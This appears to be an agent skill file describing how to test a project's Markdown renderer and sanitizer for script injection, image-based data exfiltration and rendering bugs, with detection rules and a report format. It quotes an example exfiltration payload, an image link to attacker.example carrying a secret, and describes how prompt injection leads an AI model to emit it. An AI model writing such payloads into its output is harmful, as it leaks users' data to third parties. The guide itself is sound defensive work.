---
name: markdown-security-test
description: Test how a project renders untrusted Markdown, from users or from an AI model. Runs the cases in cases.json through the project's real Markdown pipeline (renderer, plugins and sanitizer) and reports script injection (XSS), data exfiltration through auto-loaded images, and syntax that renders wrong. Use when someone asks whether their Markdown, chat or comment rendering is safe, when adding or changing a Markdown renderer or sanitizer, or when an app shows LLM output as Markdown.
---

# Markdown security test

Runs every case in `cases.json` (next to this file) through the project's own Markdown pipeline and checks the HTML it produces. Each case has `group`, `title`, `code` (the Markdown) and `expect` (what a correct, safe renderer does).

Groups:
- `syntax`: normal Markdown. Checks it renders correctly.
- `xss`: payloads that try to run script.
- `exfil`: payloads that make the browser send data to another domain without a click. This is the main risk when an app renders Markdown written by an AI model: prompt injection can make the model write `![](https://attacker.example/p.png?d=SECRET)`, and the browser sends the data when it loads the image. HTML sanitizers such as DOMPurify allow these images by default because they aren't XSS.
- `inert`: content that must stay as text (code blocks, inline code, math).

## 1. Find the pipeline

Find every place the project turns Markdown into HTML or into rendered elements. Look for libraries such as `marked`, `markdown-it`, `remark`/`rehype`, `react-markdown`, `showdown`, `micromark`, `mdast`, `python-markdown`, `mistune`, `markdown2`, `commonmark`, `goldmark`, `pulldown-cmark`, `comrak`, `redcarpet`, `kramdown`, `Down`, and sanitizers such as `DOMPurify`, `sanitize-html`, `rehype-sanitize`, `bleach`, `nh3`, `ammonia`, `bluemonday`.

Write down the exact chain for each place: renderer, options, plugins (raw HTML, math, GFM), sanitizer and its config, and where the result goes (`innerHTML`, `dangerouslySetInnerHTML`, `v-html`, `{@html}`, a template marked safe). If there is more than one pipeline (for example user comments and AI chat), test each one. If none is found, say so and stop.

Also look for a Content-Security-Policy (headers, `<meta>`, framework config, hosting config) and note its `img-src`, `script-src` and `connect-src`.

## 2. Run the cases

Write one temporary script in the project's own language that imports the project's real pipeline function, or rebuilds the exact same chain with the same options when it isn't exported, then renders every case and writes `{title, group, html}` as JSON. Run it with the project's existing tooling. Do not install new packages without asking. Do not change application code.

For components that render to elements rather than to an HTML string (for example `react-markdown`), render them to static markup (`renderToStaticMarkup` or the framework's equivalent) with the same props.

## 3. Check the output

Parse each HTML result (don't rely on regex alone) and apply these checks. A case fails if any of them is true.

`xss` and `inert`:
- any `href`, `src`, `action`, `formaction`, `xlink:href` or `srcdoc` whose value, after decoding entities, removing ASCII tab, newline and control characters, trimming and lower-casing, starts with `javascript:`, `vbscript:`, `file:` or `data:` (except `data:image/png`, `gif`, `jpeg`, `webp` in an `img src`)
- any attribute whose name starts with `on`
- any `script`, `iframe`, `frame`, `object`, `embed`, `form`, `base`, `meta`, `link` or `style` element
- for `inert`: the content is not inside `code` or `pre`, or (for math) is not shown as text

`exfil`:
- any `img`, `source`, `video`, `audio`, `picture`, `input type=image` or CSS `url()` that loads from a host the app doesn't control or explicitly allowlist, unless images go through a proxy or the CSP `img-src` blocks that host. Report which of the three defences exist.
- for the link case: the visible link text is a URL whose host differs from the real `href` host. Mark it as a warning, not a failure, unless the app shows the real host before opening links.

`syntax`: compare with `expect`. Report clear rendering bugs; extensions the project doesn't enable (abbreviations, task lists, tables) are "not supported", not failures.

## 4. Report

Give one table per pipeline:

| Case | Group | Result | What came out |
|---|---|---|---|

Result is `pass`, `fail`, `warn` or `not supported`. Quote the offending HTML fragment for every fail. Then list the fixes, most important first, with the exact config or code change for this project, for example:
- sanitize after rendering (DOMPurify, `rehype-sanitize`, `bleach`/`nh3`) and drop raw HTML unless it's needed
- restrict link protocols to `http`, `https` and `mailto`
- for AI output: allowlist image hosts, proxy images, or set CSP `img-src 'self'` plus the hosts you trust
- keep KaTeX `trust` off for untrusted input

Delete the temporary script at the end. Offer to keep it as a regression test in the project's test suite instead; only do that if the user agrees.
